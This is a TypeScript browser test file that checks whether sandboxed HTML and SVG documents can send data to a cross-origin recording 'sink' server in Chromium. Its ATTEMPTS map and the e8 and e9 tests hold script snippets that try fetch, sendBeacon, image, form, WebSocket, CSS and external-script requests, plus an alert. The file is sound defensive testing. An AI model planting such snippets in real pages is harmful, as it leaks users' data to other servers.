// SPDX-License-Identifier: AGPL-3.0-or-later
// Copyright (c) 2026 Atacama <contact@atacama.tech>

// A document cannot send data out (E1-E9). Each document tries one channel towards the sink, a
// server on another origin that records every request. The sink must see nothing. Navigation is
// not covered: CSP cannot stop it (a known CSP limit).
// Replaces tests/browser/test_view_exfil.py. Needs a Chromium: MESH_CHROMIUM=<path>; skipped
// without it (MESH_REQUIRE_BROWSER=1 makes the absence a failure).
import assert from 'node:assert/strict';
import {after, before, beforeEach, describe, test} from 'node:test';
import {ViewLab} from './browser-fixtures/batch1-view.ts';

const skip = !process.env.MESH_CHROMIUM && !process.env.MESH_REQUIRE_BROWSER ? 'MESH_CHROMIUM not set' : false;
const lab = new ViewLab();

const ATTEMPTS: Record<string, (sink: string, ws: string) => string> = {
  'e1-fetch': sink => `<script>fetch('${sink}/e1').catch(() => {});</script>`,
  'e2-beacon': sink => `<script>navigator.sendBeacon('${sink}/e2', 'x');</script>`,
  'e3-image': sink => `<script>new Image().src = '${sink}/e3';</script>`,
  'e4-form': sink => `<form id='f' action='${sink}/e4' method='post'><input name='a' value='1'></form>`
    + `<script>document.getElementById('f').submit();</script>`,
  'e5-websocket': (_sink, ws) => `<script>try { new WebSocket('${ws}/e5'); } catch (e) {}</script>`,
  'e6-css': sink => `<style>@import url('${sink}/e6a.css'); body { background: url('${sink}/e6b.png'); }</style>`,
  'e7-script': sink => `<script src='${sink}/e7.js'></script>`,
};

const htmlDoc = (name: string, body: string): string => lab.write(`exfil/${name}.html`,
  `<!doctype html><html><body><p id='ready'>ready</p>${body}</body></html>`);

describe('a document cannot send data out (E1-E9) in real Chromium', {skip}, () => {
  before(() => lab.start('view-exfil-'));
  after(() => lab.stop());
  beforeEach(() => lab.next());

  for (const name of Object.keys(ATTEMPTS).sort()) {
    test(`an HTML document cannot reach the sink: ${name}`, async () => {
      const {page, close} = await lab.page();
      try {
        const body = ATTEMPTS[name]!(lab.sink.origin, lab.sink.origin.replace('http', 'ws'));
        await page.goto(await lab.url(htmlDoc(name, body)));
        await lab.sink.assertUntouched();
      } finally { await close(); }
    });
  }

  test('e8: an alert shows no dialog', async () => {
    const {page, dialogs, close} = await lab.page();
    try {
      await page.goto(await lab.url(htmlDoc('e8-alert', "<script>alert('phish');</script>")));
      await page.waitForTimeout(500);
      assert.deepEqual(dialogs, []);
    } finally { await close(); }
  });

  test('e9: an SVG script cannot reach the sink', async () => {
    const {page, close} = await lab.page();
    try {
      const doc = lab.write('exfil/e9.svg', "<svg xmlns='http://www.w3.org/2000/svg'><script>"
        + `fetch('${lab.sink.origin}/e9').catch(() => {});</script></svg>`);
      await page.goto(await lab.url(doc));
      await lab.sink.assertUntouched();
    } finally { await close(); }
  });
});
